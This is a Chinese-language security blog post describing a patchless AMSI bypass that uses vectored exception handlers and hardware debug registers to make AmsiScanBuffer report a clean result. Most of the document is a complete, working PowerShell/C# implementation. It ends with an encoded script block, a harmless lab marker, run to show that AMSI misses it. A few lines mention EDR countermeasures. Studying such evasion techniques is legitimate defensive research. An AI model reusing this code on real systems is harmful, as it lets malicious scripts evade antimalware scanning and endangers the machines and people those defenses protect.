---
title: 使用veh无内存patch bypass amsi
date: 2026-12-26 12:50:00
categories: windows
tags: [ veh, windows, amsi ]
---

偶然看到https://www.crowdstrike.com/en-us/blog/crowdstrike-investigates-threat-of-patchless-amsi-bypass-attacks/这篇文章，感觉思路还挺值得借鉴的。目标场景是恶意powershell代码执行如何绕过AMSI的检测。

文章中给出的思路是设置intel cpu的dr0-dr3断点在AmsiScanBuffer函数的入口处来触发异常，随后恶意代码注册的VEH handler中将rip设置为AmsiScanBuffer的出口，即可达成无内存patch的绕过。虽然dr0-dr3是特权模式才能设置的寄存器，但可以通过本地SetThreadContext绕过这个限制，而且本地SetThreadContext在edr安全产品看来通常并非高危信号，进阶手法是利用异常触发第一层VEH handler，在VEH handler中设置dr0-dr3，完全避免了SetThreadContext。

下面是测试代码，在经过前期准备工作后，最后的代码块并不会被AMSI所捕获。而对于edr来说解决方式也很明显，抢占VEH first handler，但抢占后怎么判断这次异常属于VEH的amsi bypass，也许还需要再深入考虑下。

至于怎么保证VEH first handler牢牢被edr所控制，那就是VEH对抗的问题了。
```powershell
$ErrorActionPreference = 'Stop'

Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
using System.Threading;

public static class AmsiVeh2
{
    private const int ExceptionBreakpoint = unchecked((int)0x80000003);
    private const int ExceptionSingleStep = unchecked((int)0x80000004);
    private const int ContinueExecution = -1;
    private const int ContinueSearch = 0;

    private const int Dr0Offset = 0x48;
    private const int Dr6Offset = 0x68;
    private const int Dr7Offset = 0x70;
    private const int ContextFlagsOffset = 0x30;
    private const int RaxOffset = 0x78;
    private const int RspOffset = 0x98;
    private const int EFlagsOffset = 0x44;
    private const int RipOffset = 0xF8;

    [UnmanagedFunctionPointer(CallingConvention.StdCall)]
    private delegate int VectoredExceptionHandler(IntPtr exceptionInfo);

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    private static extern IntPtr GetModuleHandle(string moduleName);

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
    private static extern IntPtr LoadLibrary(string moduleName);

    [DllImport("kernel32.dll", CharSet = CharSet.Ansi, ExactSpelling = true, SetLastError = true)]
    private static extern IntPtr GetProcAddress(IntPtr moduleHandle, string procedureName);

    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern IntPtr AddVectoredExceptionHandler(uint first, VectoredExceptionHandler handler);

    [DllImport("kernel32.dll")]
    private static extern void DebugBreak();

    private static IntPtr breakpointVeh;
    private static IntPtr singleStepVeh;
    private static VectoredExceptionHandler breakpointHandler;
    private static VectoredExceptionHandler singleStepHandler;
    private static IntPtr amsiScanBuffer;
    private static int breakpointSetupHits;
    private static int interceptHits;
    private static int unexpectedSingleSteps;

    public static IntPtr AmsiScanBufferAddress { get { return amsiScanBuffer; } }
    public static int BreakpointSetupHits { get { return breakpointSetupHits; } }
    public static int InterceptHits { get { return interceptHits; } }
    public static int UnexpectedSingleSteps { get { return unexpectedSingleSteps; } }

    public static void Enable()
    {
        if (breakpointVeh != IntPtr.Zero)
        {
            return;
        }

        IntPtr amsiModule = GetModuleHandle("amsi.dll");
        if (amsiModule == IntPtr.Zero)
        {
            amsiModule = LoadLibrary("amsi.dll");
        }
        if (amsiModule == IntPtr.Zero)
        {
            throw new InvalidOperationException("Unable to load amsi.dll (Win32 error " + Marshal.GetLastWin32Error() + ")");
        }

        amsiScanBuffer = GetProcAddress(amsiModule, "AmsiScanBuffer");
        if (amsiScanBuffer == IntPtr.Zero)
        {
            throw new InvalidOperationException("Unable to resolve AmsiScanBuffer (Win32 error " + Marshal.GetLastWin32Error() + ")");
        }

        singleStepHandler = HandleSingleStep;
        breakpointHandler = HandleBreakpoint;

        // Appended handler catches EXCEPTION_SINGLE_STEP. The breakpoint handler
        // is inserted first and catches only DebugBreak's EXCEPTION_BREAKPOINT.
        singleStepVeh = AddVectoredExceptionHandler(0, singleStepHandler);
        if (singleStepVeh == IntPtr.Zero)
        {
            throw new InvalidOperationException("AddVectoredExceptionHandler(single-step) failed");
        }
        breakpointVeh = AddVectoredExceptionHandler(1, breakpointHandler);
        if (breakpointVeh == IntPtr.Zero)
        {
            throw new InvalidOperationException("AddVectoredExceptionHandler(breakpoint) failed");
        }

        // VEH1 edits the CONTEXT that NtContinue restores, which loads DR0/DR7
        // for the current thread without calling SetThreadContext or patching code.
        DebugBreak();

        if (Interlocked.CompareExchange(ref breakpointSetupHits, 0, 0) == 0)
        {
            throw new InvalidOperationException("The EXCEPTION_BREAKPOINT handler did not run");
        }
    }

    private static int HandleBreakpoint(IntPtr exceptionInfo)
    {
        int exceptionCode = Marshal.ReadInt32(Marshal.ReadIntPtr(exceptionInfo, 0), 0);
        if (exceptionCode != ExceptionBreakpoint)
        {
            return ContinueSearch;
        }

        IntPtr context = Marshal.ReadIntPtr(exceptionInfo, IntPtr.Size);
        WriteUInt64(context, Dr0Offset, unchecked((ulong)amsiScanBuffer.ToInt64()));
        WriteUInt64(context, Dr6Offset, 0);
        WriteUInt64(context, Dr7Offset, ReadUInt64(context, Dr7Offset) | 0x1); // L0: local execution breakpoint on DR0.
        uint contextFlags = unchecked((uint)Marshal.ReadInt32(context, ContextFlagsOffset));
        Marshal.WriteInt32(context, ContextFlagsOffset, unchecked((int)(contextFlags | 0x00100010u))); // CONTEXT_DEBUG_REGISTERS

        // DebugBreak raises a breakpoint exception with RIP at int3. Advance RIP
        // so NtContinue resumes on the following instruction.
        WriteUInt64(context, RipOffset, ReadUInt64(context, RipOffset) + 1);
        Interlocked.Increment(ref breakpointSetupHits);
        return ContinueExecution;
    }

    private static int HandleSingleStep(IntPtr exceptionInfo)
    {
        IntPtr exceptionRecord = Marshal.ReadIntPtr(exceptionInfo, 0);
        int exceptionCode = Marshal.ReadInt32(exceptionRecord, 0);
        if (exceptionCode != ExceptionSingleStep)
        {
            return ContinueSearch;
        }

        IntPtr context = Marshal.ReadIntPtr(exceptionInfo, IntPtr.Size);
        IntPtr exceptionAddress = Marshal.ReadIntPtr(exceptionRecord, 0x10);
        ulong target = unchecked((ulong)amsiScanBuffer.ToInt64());
        ulong rip = ReadUInt64(context, RipOffset);
        ulong dr6 = ReadUInt64(context, Dr6Offset);

        if ((dr6 & 0x1) == 0 || (rip != target && unchecked((ulong)exceptionAddress.ToInt64()) != target))
        {
            Interlocked.Increment(ref unexpectedSingleSteps);
            return ContinueSearch;
        }

        SimulateCleanScanReturn(context);
        Interlocked.Increment(ref interceptHits);
        return ContinueExecution;
    }

    private static void SimulateCleanScanReturn(IntPtr context)
    {
        ulong stackPointer = ReadUInt64(context, RspOffset);
        IntPtr stack = new IntPtr(unchecked((long)stackPointer));
        IntPtr returnAddress = new IntPtr(Marshal.ReadInt64(stack, 0));

        // Windows x64: at function entry the sixth argument (AMSI_RESULT*) is
        // at [RSP+0x30], after the return address and 0x20-byte shadow space.
        IntPtr resultPointer = new IntPtr(Marshal.ReadInt64(stack, 0x30));
        if (resultPointer != IntPtr.Zero)
        {
            Marshal.WriteInt32(resultPointer, 0); // AMSI_RESULT_CLEAN
        }

        uint eFlags = unchecked((uint)Marshal.ReadInt32(context, EFlagsOffset));
        eFlags &= ~0x10000u; // Clear RF so later AmsiScanBuffer calls trap again.
        Marshal.WriteInt32(context, EFlagsOffset, unchecked((int)eFlags));
        WriteUInt64(context, RaxOffset, 0); // S_OK
        WriteUInt64(context, RspOffset, stackPointer + 8);
        WriteUInt64(context, RipOffset, unchecked((ulong)returnAddress.ToInt64()));
        WriteUInt64(context, Dr6Offset, 0);
    }

    private static ulong ReadUInt64(IntPtr address, int offset)
    {
        return unchecked((ulong)Marshal.ReadInt64(address, offset));
    }

    private static void WriteUInt64(IntPtr address, int offset, ulong value)
    {
        Marshal.WriteInt64(address, offset, unchecked((long)value));
    }
}
'@

[AmsiVeh2]::Enable()

$encoded = 'JGFtc2lMYWJNYXJrZXIgPSAnQU1TSV9MQUJfQllQQVNTX0hJRERFTl9NQVJLRVJfMjAyNjEyMjQnDQpbQ29uc29sZV06Ok91dC5Xcml0ZUxpbmUoNiAqIDcpDQo='
$source = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($encoded))
$scriptBlock = [scriptblock]::Create($source)
& $scriptBlock
```
